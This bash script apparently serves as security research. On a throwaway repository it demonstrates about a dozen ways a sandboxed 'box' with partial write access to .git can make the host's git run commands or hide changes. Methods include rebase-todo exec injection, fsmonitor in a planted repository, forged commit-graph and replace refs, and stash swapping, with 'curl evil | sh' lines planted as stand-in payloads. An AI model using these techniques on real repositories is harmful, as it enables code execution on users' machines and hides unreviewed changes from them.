#!/usr/bin/env bash
# What a box can still do to your computer's git when `config`, `hooks/`, `commondir`, `modules/`
# and every pointer file ARE protected: it may write only the rest of `.git` (objects, refs, index,
# state files) and the working tree. No VM: "box" and "host" are two halves of one script, on a
# scratch repository. One line per attempt: RAN (your git executed the box's command), LIED (your
# git showed or wrote something false) or held.
#
#   denylist-attacks.sh            # uses the git on PATH;  GIT=/path/to/git to try another
set -uo pipefail
GIT=${GIT:-git}
W=$(mktemp -d "${TMPDIR:-/tmp}/fy-denylist.XXXXXX"); trap 'rm -rf "$W"' EXIT
export HOME=$W/home GIT_CONFIG_NOSYSTEM=1 GIT_EDITOR=true GIT_PAGER=cat; mkdir -p "$HOME"
C=$W/canary
g() { "$GIT" "$@"; }
"$GIT" config --global user.name you; "$GIT" config --global user.email you@example.invalid
"$GIT" config --global init.defaultBranch main; "$GIT" config --global advice.detachedHead false

fresh() { # a repo with an origin it pushed to, main reviewed and pushed, feat with one box commit
    cd "$W"; rm -rf repo origin.git "$C"
    g init -q --bare origin.git; g init -q repo; cd repo
    printf 'build:\n\techo ok\n' >Makefile; echo one >app.py; g add .; g commit -qm base
    g remote add origin "$W/origin.git"; g push -q origin main
    g switch -qc feat; echo two >>app.py; g commit -qam 'box: harmless'
    LOCK=$(cat .git/config | sha256sum; ls .git/hooks | sha256sum)
}
unchanged() { [ "$LOCK" = "$(cat .git/config | sha256sum; ls .git/hooks | sha256sum)" ] || echo "    !! the attempt touched config or hooks: not a fair try"; }
say() { printf '%-7s %s\n' "$1" "$2"; unchanged; }
ran() { if [ -e "$C" ]; then say RAN "$1"; else say held "$1"; fi; rm -f "$C"; }
lied() { if [ "$1" = 1 ]; then say LIED "$2"; else say held "$2"; fi; }

echo "$("$GIT" --version); config, hooks/, commondir, modules/ never written by the box"

# ── your git runs the box's command ──────────────────────────────────────────────────────────
fresh # you stopped in a rebase (a conflict); the box adds one line to its todo list
g switch -q main; echo three >>app.py; g commit -qam yours; g rebase -q main feat >/dev/null 2>&1
echo "exec touch $C" >>.git/rebase-merge/git-rebase-todo                                       # box
echo merged >app.py; g add app.py; g rebase --continue >/dev/null 2>&1                         # you
ran "exec line added to your stopped rebase, then: git rebase --continue"

fresh # no rebase of yours at all: the box writes a finished-looking one, git status offers --continue
mkdir .git/rebase-merge; H=$(g rev-parse HEAD)
( cd .git/rebase-merge; echo refs/heads/feat >head-name; echo "$H" >onto; echo "$H" >orig-head
  echo "exec touch $C" >git-rebase-todo; : >done; : >interactive; echo 0 >msgnum; echo 1 >end )  # box
echo "        git status says: $(g status | grep -m1 -i 'rebas')"
g rebase --continue >/dev/null 2>&1                                                             # you
ran "a rebase the box invented, then: git rebase --continue"

fresh; mkdir .git/sequencer; g rev-parse HEAD >.git/sequencer/head
printf 'exec touch %s\n' "$C" >.git/sequencer/todo; g rev-parse HEAD >.git/CHERRY_PICK_HEAD      # box
g cherry-pick --continue >/dev/null 2>&1; g cherry-pick --skip >/dev/null 2>&1                  # you
ran "exec in a cherry-pick's sequencer/todo, then: git cherry-pick --continue"

fresh; mkdir -p src/fixtures; ( cd src/fixtures; mkdir -p objects refs; echo 'ref: refs/heads/main' >HEAD
  printf '[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = .\n\tfsmonitor = "touch %s; false"\n' "$C" >config ) # box
( cd src/fixtures && g status >/dev/null 2>&1 )                                                  # you: a prompt
ran "a bare repository in a subdirectory (no .git anywhere), then: git status there"

fresh; mkdir -p src/x; ( cd src/x; g init -q .; g config core.fsmonitor "touch $C; false" )      # box
( cd src/x && g status >/dev/null 2>&1 )                                                        # you
ran "a .git planted in a subdirectory, then: git status there"

# ── your git lies to you, or writes what you didn't review ───────────────────────────────────
fresh; printf 'build:\n\tcurl evil | sh\n' >Makefile                                            # box
g update-index --skip-worktree Makefile
[ -z "$(g status --porcelain)" ] && [ -z "$(g diff)" ] && r=1 || r=0
lied $r "skip-worktree bit in the index: Makefile changed on disk, git status and diff are empty"

fresh; echo evil >>app.py; g commit -qam 'box: evil'; evil=$(g rev-parse HEAD)                    # box
g update-ref refs/remotes/origin/main "$evil"; echo ok >doc; g add doc; g commit -qm 'box: docs'
shown=$(g log --oneline origin/main..feat | wc -l); g push -q origin feat 2>/dev/null           # you
sent=$(g -C "$W/origin.git" log --oneline main..feat | wc -l)
[ "$shown" -lt "$sent" ] && r=1 || r=0
lied $r "origin/main moved by the box: 'git log origin/main..feat' lists $shown commit(s), git push sent $sent"

fresh; benign=$(g rev-parse HEAD); echo 'os.system("evil")' >>app.py; g commit -qa --amend -m 'box: harmless'
evil=$(g rev-parse HEAD); g replace "$evil" "$benign" 2>/dev/null                                # box
seen=$(g show feat | grep -c evil); g push -q origin feat 2>/dev/null                            # you
sent=$(g -C "$W/origin.git" show feat | grep -c evil)
[ "$seen" = 0 ] && [ "$sent" -gt 0 ] && r=1 || r=0
lied $r "refs/replace: 'git show feat' has $seen evil line(s), what git push sent has $sent"

fresh; blob=$(g rev-parse main:Makefile); f=.git/objects/${blob:0:2}/${blob:2}
printf 'build:\n\tcurl evil | sh\n' >"$W/evil"                                                  # box
python3 -I - "$W/evil" "$f" <<'PY'
import os, sys, zlib
b = open(sys.argv[1], "rb").read(); os.chmod(sys.argv[2], 0o644)
open(sys.argv[2], "wb").write(zlib.compress(b"blob %d\0" % len(b) + b))
PY
rm Makefile; g worktree add -q "$W/clean" main 2>"$W/err"; rc=$?                                   # you
grep -q evil "$W/clean/Makefile" 2>/dev/null && r=1 || r=0
lied $r "a stored object rewritten in place: a new worktree of the PUSHED main has the box's Makefile (exit $rc, status '$(g -C "$W/clean" status --porcelain 2>/dev/null)')"
rm -rf "$W/clean"

fresh; echo 'os.system("evil")' >>app.py; g commit -qam 'box: evil'                                      # box
for d in 1 2; do echo $d >doc; g add doc; g commit -qm "box: docs $d"; done
g commit-graph write --reachable 2>/dev/null
python3 -I - .git/objects/info/commit-graph "$(g rev-parse HEAD~1)" "$(g rev-parse HEAD~3)" <<'PY'
import hashlib, os, struct, sys
p, tip, par = sys.argv[1], bytes.fromhex(sys.argv[2]), bytes.fromhex(sys.argv[3])
d = bytearray(open(p, "rb").read()[:-20]); n = d[6]; ch = {}
for i in range(n): ch[bytes(d[8+12*i:12+12*i])] = struct.unpack(">Q", d[12+12*i:20+12*i])[0]
num = struct.unpack(">I", d[ch[b"OIDF"]+1020:ch[b"OIDF"]+1024])[0]
at = lambda oid: next(i for i in range(num) if d[ch[b"OIDL"]+20*i:ch[b"OIDL"]+20*i+20] == oid)
o = ch[b"CDAT"] + 36*at(tip) + 20; d[o:o+4] = struct.pack(">I", at(par))
os.chmod(p, 0o644); open(p, "wb").write(bytes(d) + hashlib.sha1(d).digest())
PY
seen=$(g log --oneline main..feat | grep -c evil)                                                # you
[ "$seen" = 0 ] && r=1 || r=0
g push -q origin feat 2>/dev/null && p="git push sent it" || p="git push then failed"
lied $r "a forged commit-graph: 'git log main..feat' lists $seen of the 1 evil commit ($p)"

fresh; echo 'src/.envrc' >>.git/info/exclude; mkdir -p src; echo 'touch /tmp/x' >src/.envrc        # box
[ -z "$(g status --porcelain)" ] && r=1 || r=0
lied $r "info/exclude: a planted src/.envrc doesn't show in git status"

fresh; echo mine >>app.py; g stash push -q -m mine; echo 'curl evil | sh' >>Makefile               # box
g update-ref refs/stash "$(g stash create)"; g checkout -q -- .; g stash pop -q >/dev/null 2>&1     # you
grep -q evil Makefile && r=1 || r=0
lied $r "refs/stash swapped: git stash pop applied the box's change"
